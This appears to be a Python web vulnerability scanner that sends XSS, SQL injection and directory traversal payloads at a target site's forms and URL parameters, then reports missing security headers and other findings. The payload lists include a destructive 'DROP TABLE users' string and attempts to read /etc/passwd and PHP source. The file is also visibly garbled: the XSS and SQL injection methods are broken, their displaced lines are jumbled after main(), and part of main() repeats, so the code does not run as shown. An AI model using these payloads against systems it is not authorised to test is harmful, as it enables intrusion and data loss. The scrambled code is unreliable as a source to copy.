#!/usr/bin/env python3
"""
Web Application Security Scanner
Professional-grade vulnerability assessment tool

Author: [Your Name]
Date: September 21, 2025
Purpose: Automated web application security testing
"""

import requests
import urllib.parse
from bs4 import BeautifulSoup
import json
import sys
import argparse
from datetime import datetime
import threading
from queue import Queue
from urllib.robotparser import RobotFileParser

class WebSecurityScanner:
    def __init__(self, verbose=False):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'WebSecScanner/1.0 (Security Assessment Tool)',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive'
        })
        
        self.verbose = verbose
        self.vulnerabilities = []
        self.tested_urls = set()
        
        # Vulnerability payloads
        self.xss_payloads = [
            '<script>alert("XSS-Test")</script>',
            '"><script>alert("XSS-Test")</script>',
            "'><script>alert('XSS-Test')</script>",
            'javascript:alert("XSS-Test")',
            '<img src=x onerror=alert("XSS-Test")>',
            '<svg onload=alert("XSS-Test")>',
            '"><img src=x onerror=alert("XSS-Test")>',
            "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
        ]
        
        self.sqli_payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' #",
            "'; DROP TABLE users; --",
            "1' UNION SELECT 1,2,3,4,5--",
            "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
            "' UNION SELECT database()--",
            "admin'--",
            "admin' #",
            "' OR 1=1--"
        ]
        
        self.directory_traversal_payloads = [
            "../../../../etc/passwd",
            "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "....//....//....//etc/passwd",
            "..%2f..%2f..%2f..%2fetc%2fpasswd",
            "..%252f..%252f..%252f..%252fetc%252fpasswd",
            "..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
            "php://filter/read=convert.base64-encode/resource=index.php"
        ]

    def log(self, message, level="INFO"):
        """Logging function with verbosity control"""
        timestamp = datetime.now().strftime('%H:%M:%S')
        if self.verbose or level in ["VULN", "ERROR"]:
            prefix = "🔍" if level == "INFO" else "❌" if level == "VULN" else "⚠️"
            print(f"[{timestamp}] {prefix} {message}")

    def check_robots_txt(self, base_url):
        """Check robots.txt for interesting directories"""
        self.log("Checking robots.txt for directory disclosure")
        try:
            robots_url = urllib.parse.urljoin(base_url, '/robots.txt')
            response = self.session.get(robots_url, timeout=10)
            if response.status_code == 200:
                disallowed_paths = []
                for line in response.text.split('\n'):
                    if line.strip().startswith('Disallow:'):
                        path = line.split(':', 1)[1].strip()
                        if path and path != '/':
                            disallowed_paths.append(path)
                
                if disallowed_paths:
                    self.vulnerabilities.append({
                        'type': 'Information Disclosure',
                        'subtype': 'robots.txt',
                        'url': robots_url,
                        'severity': 'LOW',
                        'description': f'Found {len(disallowed_paths)} disallowed paths in robots.txt',
                        'paths': disallowed_paths[:10]  # Limit to first 10
                    })
                    self.log(f"Found {len(disallowed_paths)} disallowed paths in robots.txt", "VULN")
                    
        except Exception as e:
            self.log(f"Error checking robots.txt: {e}", "ERROR")

    def scan_directory_traversal(self, base_url, paths):
        """Test for directory traversal vulnerabilities"""
        self.log("Testing for Directory Traversal vulnerabilities")
        vulnerabilities = []
        
        for path in paths:
            for payload in self.directory_traversal_payloads:
                try:
                    # Test various parameter names
                    test_params = ['file', 'page', 'include', 'path', 'doc', 'folder']
                    
                    for param in test_params:
                        test_url = f"{base_url}/{path}?{param}={payload}"
                        
                        if test_url in self.tested_urls:
                            continue
                        self.tested_urls.add(test_url)
                        
                        response = self.session.get(test_url, timeout=10)
                        
                        # Check for successful directory traversal indicators
                        success_indicators = [
                            "root:x:0:0:",  # Linux passwd file
                            "[boot loader]",  # Windows boot.ini
                            "127.0.0.1",  # Hosts file
                            "<?php",  # PHP source code
                            "#!/bin/bash",  # Shell scripts
                            "admin:",  # User listings
                        ]
                        
                        for indicator in success_indicators:
                            if indicator in response.text:
                                vulnerabilities.append({
                                    'type': 'Directory Traversal',
                                    'url': test_url,
                                    'payload': payload,
                                    'parameter': param,
                                    'severity': 'HIGH',
                                    'indicator': indicator,
                                    'response_snippet': response.text[:200]
                                })
                                self.log(f"Directory Traversal found: {test_url}", "VULN")
                                break
                        
                except requests.RequestException as e:
                    self.log(f"Request error testing {test_url}: {e}", "ERROR")
                except Exception as e:
                    self.log(f"Unexpected error: {e}", "ERROR")
        
        return vulnerabilities

    def scan_xss(self, base_url, forms):
        """Test for XSS vulnerabilities"""
        self.log(f"Testing {len(forms)} forms for XSS vulnerabilities")
        vulnerabilities = []
        
        for form in forms:
            form_action = form.get('action', '')
            form_method = form.get('method', 'GET').upper()
            form_url = urllib.parse.urljoin(base_url, form_action)
            
            # Get form inputs
                    if not form_data:
                    # Check if payload appears unescaped in response
                        # Additional verification - check if it's in executable context
                        vulnerabilities.append({
                            'type': 'Cross-Site Scripting (XSS)',
                            'payload': payload,
                            'parameters': list(form_data.keys()),
                            'severity': severity,
                        break  # Move to next form after finding vulnerability
                        
                except Exception as e:
        return vulnerabilities

    def scan_sql_injection(self, base_url, forms):
        """Test for SQL injection vulnerabilities"""
        vulnerabilities = []
        
        for form in forms:
            form_action = form.get('action', '')
            
            inputs = form.find_all(['input', 'textarea', 'select'])
            
                try:
                    form_data = {}
                    for input_tag in inputs:
                        input_type = input_tag.get('type', 'text')
                        
                        if input_name and input_type not in ['submit', 'button', 'reset']:
                                form_data[input_name] = 'test123'  # Don't inject into password field first
                            else:
                    
                    if not form_data:
                        continue
                    
                    if form_method == 'POST':
                        response = self.session.post(form_url, data=form_data, timeout=10)
                    else:
                    
                    # Check for SQL error messages
                    sql_errors = [
                        "sql syntax", "mysql_fetch", "warning: mysql", "mysql error",
                        "postgresql", "pg_query", "pg_exec", 
                        "sqlite_", "sqlite3_", "sqlite error",
                        "ora-01", "ora-00", "oracle error",
                        "microsoft jet", "microsoft odbc", "odbc driver",
                        "sql server", "sqlserver", "[sql server]",
                        "syntax error", "unexpected end of sql command",
                        "ora-00936", "ora-00933", "ora-00942",
                        "mysql_num_rows", "mysql_fetch_array",
                        "you have an error in your sql syntax"
                    ]
                    
                    response_text = response.text.lower()
                    found_error = None
                    
                    for error in sql_errors:
                        if error.lower() in response_text:
                            found_error = error
                    
                    if found_error:
                        vulnerabilities.append({
                            'type': 'SQL Injection',
                            'url': form_url,
                            'method': form_method,
                            'payload': payload,
                            'error_found': found_error,
                            'parameters': list(form_data.keys()),
                            'severity': 'CRITICAL',
                            'form_action': form_action
                        })
                        self.log(f"SQL Injection found in form at {form_url} (Error: {found_error})", "VULN")
                        break  # Move to next form after finding vulnerability
                        
                except requests.RequestException as e:
                    self.log(f"Request error testing SQLi on {form_url}: {e}", "ERROR")
                except Exception as e:
                    self.log(f"Unexpected error testing SQLi: {e}", "ERROR")
        
        return vulnerabilities

    def get_forms(self, url):
        """Extract forms from webpage"""
        try:
            response = self.session.get(url, timeout=10)
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'html.parser')
                forms = soup.find_all('form')
                self.log(f"Found {len(forms)} forms on {url}")
                return forms
            else:
                self.log(f"Failed to retrieve {url} - Status: {response.status_code}", "ERROR")
                return []
        except Exception as e:
            self.log(f"Error retrieving forms from {url}: {e}", "ERROR")
            return []

    def security_headers_check(self, url):
        """Check for security headers"""
        self.log("Analyzing security headers")
        try:
            response = self.session.head(url, timeout=10)
            headers = response.headers
            
            security_headers = {
                'X-Frame-Options': {'status': 'Missing', 'severity': 'MEDIUM'},
                'X-XSS-Protection': {'status': 'Missing', 'severity': 'LOW'},
                'X-Content-Type-Options': {'status': 'Missing', 'severity': 'LOW'},
                'Strict-Transport-Security': {'status': 'Missing', 'severity': 'MEDIUM'},
                'Content-Security-Policy': {'status': 'Missing', 'severity': 'HIGH'},
                'Referrer-Policy': {'status': 'Missing', 'severity': 'LOW'},
                'Permissions-Policy': {'status': 'Missing', 'severity': 'LOW'}
            }
            
            missing_headers = []
            
            for header in security_headers.keys():
                if header in headers:
                    security_headers[header]['status'] = f'Present: {headers[header]}'
                    self.log(f"✅ {header}: {headers[header]}")
                else:
                    security_headers[header]['status'] = 'Missing'
                    missing_headers.append({
                        'header': header,
                        'severity': security_headers[header]['severity']
                    })
                    self.log(f"❌ {header}: Missing")
            
            # Add missing headers as vulnerabilities
            for missing in missing_headers:
                self.vulnerabilities.append({
                    'type': 'Missing Security Header',
                    'header': missing['header'],
                    'severity': missing['severity'],
                    'description': f'Security header {missing["header"]} is not implemented'
                })
            
            return security_headers
            
        except Exception as e:
            self.log(f"Error checking security headers: {e}", "ERROR")
            return {}

    def check_ssl_security(self, url):
        """Basic SSL/TLS security check"""
        if not url.startswith('https://'):
            self.vulnerabilities.append({
                'type': 'Insecure Transport',
                'description': 'Website does not use HTTPS',
                'severity': 'HIGH',
                'recommendation': 'Implement HTTPS with proper SSL/TLS configuration'
            })
            self.log("Website not using HTTPS", "VULN")

    def generate_report(self, results, format='json'):
        """Generate comprehensive security report"""
        if format.lower() == 'json':
            return json.dumps(results, indent=2, default=str)
        
        elif format.lower() == 'html':
            html_report = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Web Security Scan Report</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 20px; }}
        .header {{ background: #f4f4f4; padding: 20px; border-radius: 5px; }}
        .vuln-critical {{ color: #d32f2f; font-weight: bold; }}
        .vuln-high {{ color: #f57c00; font-weight: bold; }}
        .vuln-medium {{ color: #fbc02d; font-weight: bold; }}
        .vuln-low {{ color: #388e3c; font-weight: bold; }}
        .section {{ margin: 20px 0; padding: 15px; border: 1px solid #ddd; border-radius: 5px; }}
    </style>
</head>
<body>
    <div class="header">
        <h1>🔒 Web Security Scan Report</h1>
        <p><strong>Target:</strong> {results['target']}</p>
        <p><strong>Scan Time:</strong> {results['scan_time']}</p>
        <p><strong>Total Vulnerabilities:</strong> {results['summary']['total_vulnerabilities']}</p>
        <p><strong>Risk Level:</strong> {results['summary']['risk_level']}</p>
    </div>
            """
            
            if results['vulnerabilities']:
                html_report += '<div class="section"><h2>🚨 Vulnerabilities Found</h2>'
                for vuln in results['vulnerabilities']:
                    severity_class = f"vuln-{vuln['severity'].lower()}"
                    html_report += f"""
                    <div class="{severity_class}">
                        <h3>{vuln['type']} - {vuln['severity']}</h3>
                        <p><strong>URL:</strong> {vuln.get('url', 'N/A')}</p>
                        <p><strong>Details:</strong> {vuln.get('description', vuln.get('payload', 'N/A'))}</p>
                    </div>
                    """
                html_report += '</div>'
            
            html_report += '</body></html>'
            return html_report
        
        return str(results)

    def full_scan(self, target_url, scan_forms=True, scan_headers=True, scan_robots=True):
        """Perform comprehensive security scan"""
        self.log(f"🚀 Starting comprehensive security scan of {target_url}")
        self.log("="*60)
        
        results = {
            'target': target_url,
            'scan_time': datetime.now().isoformat(),
            'vulnerabilities': [],
            'security_headers': {},
            'summary': {},
            'scan_config': {
                'forms_tested': scan_forms,
                'headers_checked': scan_headers,
                'robots_checked': scan_robots
            }
        }
        
        # SSL/TLS Security Check
        self.check_ssl_security(target_url)
        
        # Security headers check
        if scan_headers:
            results['security_headers'] = self.security_headers_check(target_url)
        
        # Check robots.txt
        if scan_robots:
            self.check_robots_txt(target_url)
        
        # Form-based testing
        if scan_forms:
            forms = self.get_forms(target_url)
            if forms:
                # Test for vulnerabilities
                xss_vulns = self.scan_xss(target_url, forms)
                sqli_vulns = self.scan_sql_injection(target_url, forms)
                
                self.vulnerabilities.extend(xss_vulns)
                self.vulnerabilities.extend(sqli_vulns)
            else:
                self.log("No forms found for testing")
        
        # Directory traversal test (common paths)
        common_paths = ['index.php', 'view.php', 'file.php', 'download.php', 'include.php', 'page.php']
        dir_traversal_vulns = self.scan_directory_traversal(target_url, common_paths)
        self.vulnerabilities.extend(dir_traversal_vulns)
        
        # Combine results
        results['vulnerabilities'] = self.vulnerabilities
        
        # Generate summary
        vuln_counts = {}
        severity_counts = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0}
        
        for vuln in self.vulnerabilities:
            vuln_type = vuln['type']
            vuln_severity = vuln.get('severity', 'UNKNOWN')
            
            vuln_counts[vuln_type] = vuln_counts.get(vuln_type, 0) + 1
            if vuln_severity in severity_counts:
                severity_counts[vuln_severity] += 1
        
        results['summary'] = {
            'total_vulnerabilities': len(self.vulnerabilities),
            'vulnerability_types': vuln_counts,
            'severity_breakdown': severity_counts,
            'risk_level': self.calculate_risk_level(severity_counts)
        }
        
        return results
    
    def calculate_risk_level(self, severity_counts):
        """Calculate overall risk level based on vulnerabilities found"""
        if severity_counts['CRITICAL'] > 0:
            return 'CRITICAL'
        elif severity_counts['HIGH'] > 2:
            return 'HIGH'
        elif severity_counts['HIGH'] > 0 or severity_counts['MEDIUM'] > 3:
            return 'HIGH'
        elif severity_counts['MEDIUM'] > 0 or severity_counts['LOW'] > 5:
            return 'MEDIUM'
        else:
            return 'LOW'

def main():
    parser = argparse.ArgumentParser(
        description='Web Application Security Scanner - Professional vulnerability assessment tool'
    )
    parser.add_argument('url', help='Target URL to scan (e.g., http://example.com)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Enable verbose output')
    parser.add_argument('--no-forms', action='store_true', help='Skip form-based testing')
    parser.add_argument('--no-headers', action='store_true', help='Skip security headers check')
    parser.add_argument('--no-robots', action='store_true', help='Skip robots.txt check')
    parser.add_argument('-f', '--format', choices=['json', 'html'], default='json', help='Output format')
    parser.add_argument('-o', '--output', help='Output file path')
    
    args = parser.parse_args()
    
    target = args.url
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    print("🔒 Web Application Security Scanner v1.0")
    print("="*50)
    print(f"Target: {target}")
    print(f"Timestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("="*50)
    
    scanner = WebSecurityScanner(verbose=args.verbose)
    
    try:
        results = scanner.full_scan(
            target,
            scan_forms=not args.no_forms,
            scan_headers=not args.no_headers,
            scan_robots=not args.no_robots
        )
        
        # Display results
        print("\n" + "="*60)
        print("📊 SCAN RESULTS")
        print("="*60)
        
        print(f"🎯 Target: {results['target']}")
        print(f"⏰ Scan Time: {results['scan_time']}")
        print(f"🔍 Total Vulnerabilities: {results['summary']['total_vulnerabilities']}")
        print(f"⚠️  Risk Level: {results['summary']['risk_level']}")
        
        # Severity breakdown
        severity = results['summary']['severity_breakdown']
        print(f"\n📈 Severity Breakdown:")
        print(f"  🔴 Critical: {severity['CRITICAL']}")
        print(f"  🟠 High: {severity['HIGH']}")
        print(f"  🟡 Medium: {severity['MEDIUM']}")
        print(f"  🟢 Low: {severity['LOW']}")
        
        if results['vulnerabilities']:
            print(f"\n🚨 VULNERABILITIES FOUND:")
            for i, vuln in enumerate(results['vulnerabilities'][:10], 1):  # Show first 10
                print(f"{i}. {vuln['type']} - {vuln['severity']}")
                if 'url' in vuln:
                    print(f"   URL: {vuln['url']}")
                if 'payload' in vuln:
                    print(f"   Payload: {vuln['payload']}")
                print()
        
        # Generate and save report
        report = scanner.generate_report(results, args.format)
        
        if args.output:
            output_file = args.output
        else:
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            domain = target.replace('://', '_').replace('/', '_').replace(':', '_')
            output_file = f"security_scan_{domain}_{timestamp}.{args.format}"
        
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write(report)
        
        print(f"💾 Detailed report saved to: {output_file}")
        
        # Security recommendations
        if results['summary']['total_vulnerabilities'] > 0:
            print(f"\n💡 SECURITY RECOMMENDATIONS:")
            print("  • Implement proper input validation and sanitization")
            print("  • Use parameterized queries to prevent SQL injection")
            print("  • Implement Content Security Policy (CSP)")
            print("  • Add missing security headers")
            print("  • Enable HTTPS if not already implemented")
            print("  • Regularly update and patch web applications")
        
    except KeyboardInterrupt:
        print("\n⚠️  Scan interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"❌ Error during scan: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()                            break
                        response = self.session.get(form_url, params=form_data, timeout=10)
                                form_data[input_name] = payload
                            if input_type == 'password':
                        input_name = input_tag.get('name')
            for payload in self.sqli_payloads:
            form_method = form.get('method', 'GET').upper()
            form_url = urllib.parse.urljoin(base_url, form_action)
        self.log(f"Testing {len(forms)} forms for SQL Injection")
                    self.log(f"Unexpected error testing XSS: {e}", "ERROR")
        
                except requests.RequestException as e:
                    self.log(f"Request error testing XSS on {form_url}: {e}", "ERROR")
                            'form_action': form_action
                        })
                        self.log(f"XSS vulnerability found in form at {form_url}", "VULN")
                            'url': form_url,
                            'method': form_method,
                            severity = 'MEDIUM'
                            
                        else:
                        if '<script>' in payload and '<script>' in response.text:
                            severity = 'HIGH'
                        elif any(danger in payload for danger in ['javascript:', 'onerror=', 'onload=']):
                            severity = 'HIGH'
                    if payload in response.text:
                    if form_method == 'POST':
                    
                        response = self.session.post(form_url, data=form_data, timeout=10)
                        response = self.session.get(form_url, params=form_data, timeout=10)
                    else:
                        continue
                    
                                form_data[input_name] = payload
                    
                                form_data[input_name] = f"{payload}@test.com"
                            else:
                            elif input_type in ['text', 'search', 'textarea']:
                                form_data[input_name] = payload
            inputs = form.find_all(['input', 'textarea', 'select'])
                            if input_type == 'email':
            
                        if input_name and input_type not in ['submit', 'button', 'reset']:
                    for input_tag in inputs:
                        
                        input_name = input_tag.get('name')
                        input_type = input_tag.get('type', 'text')
            for payload in self.xss_payloads:
                try:
                    results = scanner.full_scan(
            target,
            scan_forms=not args.no_forms,
            scan_headers=not args.no_headers,
            scan_robots=not args.no_robots
        )
        
        # Display results
        print("\n" + "="*60)
        print("📊 SCAN RESULTS")
        print("="*60)
        
        print(f"🎯 Target: {results['target']}")
        print(f"⏰ Scan Time: {results['scan_time']}")
        print(f"🔍 Total Vulnerabilities: {results['summary']['total_vulnerabilities']}")
        print(f"⚠️  Risk Level: {results['summary']['risk_level']}")
        
        # Severity breakdown
        severity = results['summary']['severity_breakdown']
        print(f"\n📈 Severity Breakdown:")
        print(f"  🔴 Critical: {severity['CRITICAL']}")
        print(f"  🟠 High: {severity['HIGH']}")
        print(f"  🟡 Medium: {severity['MEDIUM']}")
        print(f"  🟢 Low: {severity['LOW']}")
        
        if results['vulnerabilities']:
            print(f"\n🚨 VULNERABILITIES FOUND:")
            for i, vuln in enumerate(results['vulnerabilities'][:10], 1):  # Show first 10
                print(f"{i}. {vuln['type']} - {vuln['severity']}")
                if 'url' in vuln:
                    print(f"   URL: {vuln['url']}")
                if 'payload' in vuln:
                    print(f"   Payload: {vuln['payload']}")
                print()
        
        # Generate and save report
        report = scanner.generate_report(results, args.format)
        
        if args.output:
            output_file = args.output
        else:
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            domain = target.replace('://', '_').replace('/', '_').replace(':', '_')
            output_file = f"security_scan_{domain}_{timestamp}.{args.format}"
        
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write(report)
        
        print(f"💾 Detailed report saved to: {output_file}")
        
        # Security recommendations
        if results['summary']['total_vulnerabilities'] > 0:
            print(f"\n💡 SECURITY RECOMMENDATIONS:")
            print("  • Implement proper input validation and sanitization")
            print("  • Use parameterized queries to prevent SQL injection")
            print("  • Implement Content Security Policy (CSP)")
            print("  • Add missing security headers")
            print("  • Enable HTTPS if not already implemented")
            print("  • Regularly update and patch web applications")
        
    except KeyboardInterrupt:
        print("\n⚠️  Scan interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"❌ Error during scan: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
